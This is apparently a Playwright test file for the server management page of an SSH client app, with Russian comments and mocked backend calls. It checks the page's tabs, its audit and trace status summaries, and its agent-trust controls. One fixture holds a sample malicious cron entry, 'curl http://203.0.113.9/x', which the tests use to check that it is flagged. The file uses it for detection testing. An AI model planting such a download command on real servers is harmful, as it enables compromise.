import { test, expect, type Page } from "@playwright/test";
import { mockTauriInvoke, emitTauriEvent, tracesLast } from "./helpers";

/**
 * Страница сервера: кнопка «Управление» в строке, вкладки слева, встроенные
 * «История подключений», «Файлы», «Пробросы» и «Доступ агента». Экраны
 * графиков, защиты, аудита, CI и очереди проверяются в своих тестах — здесь
 * только то, что они стоят вкладками. Локаль тестов — uz.
 */
function host(id: number, name: string, extra: Record<string, unknown> = {}) {
  return {
    id, groupId: null, name, hostname: `10.0.0.${id}`, port: 22, username: "root",
    identityId: null, authMethod: "password", color: null, icon: null, jumpHostId: null,
    forwardAgent: false, agentAccess: false, agentSudoRead: null, agentNotes: null,
    keepAliveInterval: 30, description: null, recordMode: "inherit",
    lastConnectedAt: null, osId: null, avatar: null,
    createdAt: "2026-08-18T00:00:00Z", updatedAt: "2026-08-18T00:00:00Z", ...extra,
  };
}

const forward = (id: number, hostId: number, label: string) => ({
  id, hostId, kind: "local", label, localHost: "127.0.0.1", localPort: 8000 + id,
  remoteHost: "127.0.0.1", remotePort: 80, autoStart: false,
  createdAt: "2026-08-18T00:00:00Z", updatedAt: "2026-08-18T00:00:00Z",
});

interface State {
  hosts: ReturnType<typeof host>[];
  calls: string[];
  trust: { hostId: number; expiresAt: number }[];
  /** Что программа знает о сервере сама: для блока состояния в «Обзоре». */
  audit?: unknown;
  catalog?: unknown[];
  runs?: unknown[];
  /** Итоги сверки: полный и обычный. */
  traces?: unknown[];
  queue?: unknown[];
}

const fresh = (): State => ({
  hosts: [
    host(1, "web-1", { agentAccess: true, agentSudoRead: "ufw status\nss -tlnp", description: "Витрина" }),
    host(2, "db-1"),
  ],
  calls: [],
  trust: [],
});

async function start(page: Page, state: State, path = "/hosts") {
  await mockTauriInvoke(page, {
    hosts_list: () => state.hosts,
    hosts_probe: (a: any) => a.hostIds.map((hostId: number) => ({ hostId, state: "unknown" })),
    groups_list: () => [], snippets_list: () => [], identities_list: () => [],
    settings_all: () => ({}), settings_get: () => null, settings_set: () => {},
    ssh_active_sessions: () => [],
    ssh_connect: (a: any) => { state.calls.push(`connect:${a.hostId}`); return { sessionId: "hub-session-1" }; },
    ssh_disconnect: () => {}, ssh_send: () => {}, ssh_resize: () => {},
    master_status: () => ({ enabled: false, unlocked: false, lockoutSecondsLeft: 0, failedAttempts: 0, minLength: 12 }),
    agent_trust_list: () => state.trust,
    audit_last: (a: any) => { state.calls.push(`audit_last:${a.hostId}`); return state.audit ?? null; },
    protect_catalog: () => state.catalog ?? [],
    protect_history: () => state.runs ?? [],
    traces_findings: (a: any) => { state.calls.push(`traces_findings:${a.hostId}`); return tracesLast(...(state.traces ?? [])); },
    agent_queue_all: () => state.queue ?? [],
    agent_trust_revoke: (a: any) => {
      state.calls.push(`revoke:${a.hostId}`);
      state.trust = state.trust.filter((item) => item.hostId !== a.hostId);
      return true;
    },
    connection_history: (a: any) => {
      state.calls.push(`history:${a.hostId}`);
      return [{ id: 1, hostId: a.hostId, sessionId: "s-1", startedAt: "2026-12-22T10:00:00Z", endedAt: "2026-12-22T10:30:00Z", status: "success", error: null, recordings: [] }];
    },
    host_unlinked_recordings: () => [],
    recordings_list: () => [],
    port_forwards_list: () => [forward(1, 1, "web-admin"), forward(2, 2, "db-tunnel")],
    port_forwards_active: () => [],
    sftp_edit_list: () => [],
    sftp_connect: (a: any) => { state.calls.push(`sftp:${a.hostId}`); return { sessionId: `files-${a.hostId}` }; },
    sftp_home: () => "/srv",
    sftp_parent: () => "/",
    sftp_list: () => [{ name: "app.conf", path: "/srv/app.conf", kind: "file", size: 10, modified: 1_780_000_000 }],
    local_home: () => "/home/tester",
    local_parent: () => "/home",
    local_list: () => [{ name: "notes.txt", path: "/home/tester/notes.txt", kind: "file", size: 10, modified: 1_780_000_000 }],
  } as never);
  await page.goto(path);
}

const tab = (page: Page, id: string) => page.getByTestId(`host-hub-tab-${id}`);

test.describe("страница сервера", () => {
  test("«Управление» в строке открывает страницу сервера с обзором; щелчок по строке по-прежнему не уводит", async ({ page }) => {
    const state = fresh();
    await start(page, state);
    const row = page.getByTestId("host-row").filter({ hasText: "web-1" });
    await row.getByTestId("host-manage").click();

    await expect(page).toHaveURL(/\/hosts\/1\/manage$/);
    await expect(page.getByTestId("host-hub-name")).toHaveText("web-1");
    await expect(tab(page, "manage")).toHaveAttribute("aria-current", "page");
    const overview = page.getByTestId("host-hub-overview");
    await expect(overview.getByTestId("host-hub-fact-last")).toBeVisible();
    await expect(overview.getByTestId("host-hub-description")).toHaveText("Витрина");
    // Все двенадцать вкладок на месте.
    await expect(page.locator('[data-testid^="host-hub-tab-"]')).toHaveCount(12);

    // Сетки разделов в обзоре больше нет: вкладки — только слева.
    await expect(overview.locator('[data-testid^="host-hub-card-"]')).toHaveCount(0);
    await tab(page, "history").click();
    await expect(page).toHaveURL(/\/hosts\/1\/history$/);
    await expect(tab(page, "history")).toHaveAttribute("aria-current", "page");
    await expect(page.getByTestId("history-row")).toHaveCount(1);
    expect(state.calls).toContain("history:1");

    await page.getByTestId("host-hub-back").click();
    await expect(page).toHaveURL(/\/hosts$/);
  });

  test("состояние в обзоре: данных нет — «не проверяли», без нулей; сервер при открытии не читается", async ({ page }) => {
    const state = fresh();
    await start(page, state, "/hosts/2/manage");
    const block = page.getByTestId("host-hub-state");
    await expect(block.locator("button")).toHaveCount(6);
    for (const id of ["protect", "audit", "attacks", "traces"]) {
      const row = page.getByTestId(`host-hub-state-${id}`);
      await expect(row).toHaveAttribute("data-tone", "muted");
      // Ни одной цифры: ноль выглядел бы как «всё в порядке».
      await expect(row).not.toContainText(/\d/);
    }
    // Читается только своё: база и память программы.
    expect(state.calls.filter((call) => !call.startsWith("audit_last") && !call.startsWith("traces_findings"))).toEqual([]);

    // Строка ведёт на свою вкладку.
    await page.getByTestId("host-hub-state-agent").click();
    await expect(page).toHaveURL(/\/hosts\/2\/agent$/);
  });

  test("состояние в обзоре: меры по последнему аудиту, находки сверки, очередь и доверие", async ({ page }) => {
    const state = fresh();
    const now = Math.floor(Date.now() / 1000);
    const check = (id: string, status: string, severity: string | null = null) => ({
      id, group: "ssh", status, severity, notCheckedReason: status === "notChecked" ? "needsPrivileges" : null,
      evidence: [], fix: null, qualifiers: [], params: {},
    });
    state.audit = {
      auditId: "a-1", hostId: 1, address: "10.0.0.1:22", user: "root", startedAt: now - 700, finishedAt: now - 600,
      root: true, distro: { id: "ubuntu", version: "24.04" }, stopped: null, error: null,
      counts: { critical: 0, high: 1, medium: 1, low: 0 },
      checks: [check("A1", "passed"), check("A2", "finding", "high"), check("A3", "passed"), check("D1", "finding", "medium"), check("B1", "notChecked")],
    };
    const measure = (id: string, findings: string[]) => ({ id, findings, titleKey: "protect.measure.ssh.a2", consequenceKey: null, optional: false, choices: [] });
    state.catalog = [{ id: "ssh", number: "П1", titleKey: "protect.protocol.ssh", canLockOut: true, order: 1, measures: [measure("ssh.a1", ["A1"]), measure("ssh.a2", ["A2"]), measure("ssh.a3", ["A3"])] }];
    const compared = {
      hostId: 1, loginUser: "root", status: "compared", reason: null,
      findings: [{ id: "f-1", kind: "cron", what: "cron_download_exec", red: true, change: "added", subject: "/etc/cron.d/x:1", firstSeenAt: now - 60, text: "curl http://203.0.113.9/x", partial: false }],
      gone: [], notChecked: [], partial: [], unparsed: 0, notCovered: [], reviewed: true, takenAt: now - 86_400, full: true, checkedAt: now - 600,
    };
    // Обычная сверка позже ничего не нашла: находку полной она не отменяет.
    state.traces = [compared, { ...compared, findings: [], full: false, checkedAt: now - 60 }];
    state.queue = [{ hostId: 1, paused: false, busyByHuman: false, humanKind: null, running: null, freeSlots: 3,
      waiting: [{ jobId: "j-1", intent: "x", steps: 1, approvedAt: Date.now(), expiresInSecs: 600, reason: "order", client: "c", load: null }, { jobId: "j-2", intent: "y", steps: 1, approvedAt: Date.now(), expiresInSecs: 600, reason: "order", client: "c", load: null }] }];
    state.trust = [{ hostId: 1, expiresAt: Date.now() + 30 * 60_000 }];
    await start(page, state, "/hosts/1/manage");

    // «Защита»: две меры из трёх держатся.
    const protect = page.getByTestId("host-hub-state-protect");
    await expect(protect).toHaveAttribute("data-tone", "warn");
    await expect(protect).toContainText("3 dan 2");
    // «Аудит»: две находки, одна серьёзная; непроверенное названо отдельно.
    const audit = page.getByTestId("host-hub-state-audit");
    await expect(audit).toHaveAttribute("data-tone", "danger");
    await expect(audit).toContainText("topilmalar: 2");
    await expect(audit).toContainText("tekshirilmadi: 1");
    // «Следы»: тревожная находка — красным; текста сервера в обзоре нет.
    const traces = page.getByTestId("host-hub-state-traces");
    await expect(traces).toHaveAttribute("data-tone", "danger");
    await expect(traces).toContainText("topilmalar: 1");
    await expect(traces).not.toContainText("curl");
    await expect(traces).not.toContainText("/etc/cron.d");
    // «Атаки» в этом запуске не проверялись.
    await expect(page.getByTestId("host-hub-state-attacks")).toHaveAttribute("data-tone", "muted");
    await expect(page.getByTestId("host-hub-state-agent-queue")).toContainText("kutmoqda: 2");
    await expect(page.getByTestId("host-hub-state-agent")).toHaveAttribute("data-tone", "warn");

    // Полная проверка новее и без находок: непринятое обычной сверки всё равно в счёте.
    state.traces = [{ ...compared, findings: [], checkedAt: now - 10 }, { ...compared, full: false, checkedAt: now - 60 }];
    await page.reload();
    await expect(traces).toHaveAttribute("data-tone", "danger");
    await expect(traces).toContainText("topilmalar: 1");
    await expect(traces).not.toContainText("farq topilmadi");

    await traces.click();
    await expect(page).toHaveURL(/\/hosts\/1\/traces$/);
  });

  test("состояние в обзоре: меры, которые Darwaza меняла после аудита, не названы держащимися", async ({ page }) => {
    const state = fresh();
    const now = Math.floor(Date.now() / 1000);
    const passed = (id: string) => ({
      id, group: "ssh", status: "passed", severity: null, notCheckedReason: null, evidence: [], fix: null, qualifiers: [], params: {},
    });
    state.audit = {
      auditId: "a-1", hostId: 1, address: "10.0.0.1:22", user: "root", startedAt: now - 700, finishedAt: now - 600,
      root: true, distro: null, stopped: null, error: null, counts: { critical: 0, high: 0, medium: 0, low: 0 },
      checks: [passed("A1"), passed("D1")],
    };
    const protocol = (id: string, order: number, finding: string) => ({
      id, number: `П${order}`, titleKey: `protect.protocol.${id}`, canLockOut: false, order,
      measures: [{ id: `${id}.m`, findings: [finding], titleKey: "protect.measure.ssh.a2", consequenceKey: null, optional: false, choices: [] }],
    });
    state.catalog = [protocol("ssh", 1, "A1"), protocol("kernel", 2, "D1")];
    // Меры ядра сняли, пока аудит ещё шёл: проверку они могли пройти раньше.
    state.runs = [{
      id: "r1", hostId: 1, protocolId: "kernel", startedAt: now - 660, finishedAt: now - 650, outcome: "done", errorCode: null,
      filePath: "", hashBefore: null, hashAfter: null, measures: '["kernel.m"]', outcomes: {}, kind: "remove",
    }];
    await start(page, state, "/hosts/1/manage");

    const protect = page.getByTestId("host-hub-state-protect");
    await expect(protect).toContainText("2 dan 1");
    await expect(protect).toContainText("tekshirilmadi: 1");
    await expect(protect).toHaveAttribute("data-tone", "warn");
  });

  test("состояние в обзоре: первый снимок не читается как «отличий нет», старый аудит — приглушён и без числа находок", async ({ page }) => {
    const state = fresh();
    const now = Math.floor(Date.now() / 1000);
    state.audit = {
      auditId: "a-old", hostId: 1, address: "10.0.0.1:22", user: "root", startedAt: now - 30 * 86_400 - 100, finishedAt: now - 30 * 86_400,
      root: true, distro: null, stopped: null, error: null, counts: { critical: 0, high: 0, medium: 0, low: 0 }, checks: [],
    };
    state.traces = [{
      hostId: 1, loginUser: "root", status: "first_snapshot", reason: null, findings: [], gone: [], notChecked: [], partial: [], unparsed: 0,
      notCovered: [], reviewed: false, takenAt: now - 60, full: false, checkedAt: now - 60,
    }];
    await start(page, state, "/hosts/1/manage");

    const traces = page.getByTestId("host-hub-state-traces");
    await expect(traces).toHaveAttribute("data-tone", "warn");
    await expect(traces).toContainText("birinchi surat olindi");
    await expect(traces).not.toContainText("farq topilmadi");

    const audit = page.getByTestId("host-hub-state-audit");
    await expect(audit).toHaveAttribute("data-tone", "muted");
    await expect(audit).not.toContainText("topilmalar");
  });

  test("в меню «⋯» остались только короткие действия", async ({ page }) => {
    const state = fresh();
    await start(page, state);
    const row = page.getByTestId("host-row").filter({ hasText: "web-1" });
    await row.getByTestId("host-actions-menu").click();
    const menu = page.getByTestId("host-actions-list");
    await expect(menu.getByRole("menuitem")).toHaveCount(2);
    await expect(menu.getByTestId("host-menu-trust")).toBeVisible();
    await expect(menu.getByTestId("host-menu-delete")).toBeVisible();
  });

  test("«Подключиться» со страницы сервера открывает сеанс", async ({ page }) => {
    const state = fresh();
    await start(page, state, "/hosts/2/manage");
    await expect(page.getByTestId("host-hub-name")).toHaveText("db-1");
    await page.getByTestId("host-hub-connect").click();
    await expect.poll(() => state.calls).toContain("connect:2");
  });

  test("«Файлы»: правая панель сразу открыта на этом сервере", async ({ page }) => {
    const state = fresh();
    await start(page, state, "/hosts/2/manage");
    await tab(page, "files").click();
    await expect(page).toHaveURL(/\/hosts\/2\/files$/);
    await expect.poll(() => state.calls).toContain("sftp:2");
    await emitTauriEvent(page, "session:status", { event: "status", sessionId: "files-2", status: "CONNECTED" });
    await expect(page.getByTestId("files-source-right")).toHaveValue("host:2");
    await expect(page.getByTestId("files-entry-right")).toHaveCount(1);
  });

  test("«Пробросы»: только пробросы этого сервера, новый заводится для него", async ({ page }) => {
    const state = fresh();
    await start(page, state, "/hosts/1/forwards");
    const table = page.getByTestId("forwards-table");
    await expect(table).toContainText("web-admin");
    await expect(table).not.toContainText("db-tunnel");

    await page.goto("/hosts/2/forwards");
    await expect(page.getByTestId("forwards-table")).toContainText("db-tunnel");
    await page.getByTestId("forward-add").click();
    await expect(page.getByTestId("forward-host-select")).toHaveValue("2");
  });

  test("«Доступ агента»: показывает, что открыто, и не переключает доступ; доверие открывает прежнее окно", async ({ page }) => {
    const state = fresh();
    await start(page, state, "/hosts/1/agent");
    const panel = page.getByTestId("host-hub-agent");
    await expect(panel.getByTestId("host-hub-agent-state")).toHaveAttribute("data-on", "true");
    await expect(panel.getByTestId("host-hub-agent-sudo")).toContainText("ufw status");
    await expect(panel.getByTestId("host-hub-agent-sudo")).toContainText("ss -tlnp");
    // Переключателя доступа на вкладке нет: он там, где стоит подтверждение.
    await expect(panel.getByRole("checkbox")).toHaveCount(0);
    await panel.getByTestId("host-hub-agent-trust-start").click();
    await expect(page.getByRole("alertdialog")).toBeVisible();

    // Серверу без доступа доверие не предлагается.
    await page.goto("/hosts/2/agent");
    await expect(page.getByTestId("host-hub-agent-state")).toHaveAttribute("data-on", "false");
    await expect(page.getByTestId("host-hub-agent-trust")).toHaveCount(0);
  });

  test("действующее доверие видно на вкладке и в обзоре и останавливается здесь же, без вопроса", async ({ page }) => {
    const state = fresh();
    state.trust = [{ hostId: 1, expiresAt: Date.now() + 30 * 60_000 }];
    await start(page, state, "/hosts/1/manage");
    // В обзоре действующее доверие выделено, а не стоит рядовым фактом.
    await expect(page.getByTestId("host-hub-fact-agent").locator("dd")).toHaveAttribute("data-warn", "true");

    await tab(page, "agent").click();
    await expect(page.getByTestId("host-hub-agent-trust-state")).toContainText(/2\d:\d\d/);
    await expect(page.getByTestId("host-hub-agent-trust-start")).toHaveCount(0);
    await page.getByTestId("host-hub-agent-trust-stop").click();
    await expect.poll(() => state.calls).toContain("revoke:1");
    await expect(page.getByRole("alertdialog")).toHaveCount(0);
    // Доверия нет — на месте остановки снова кнопка включения.
    await expect(page.getByTestId("host-hub-agent-trust-stop")).toHaveCount(0);
    await expect(page.getByTestId("host-hub-agent-trust-start")).toBeVisible();
  });

  test("сервера с таким номером нет — страница говорит об этом, а не рисует пустые вкладки", async ({ page }) => {
    const state = fresh();
    await start(page, state, "/hosts/99/manage");
    await expect(page.getByTestId("host-hub-missing")).toBeVisible();
    await expect(page.locator('[data-testid^="host-hub-tab-"]')).toHaveCount(0);
  });
});
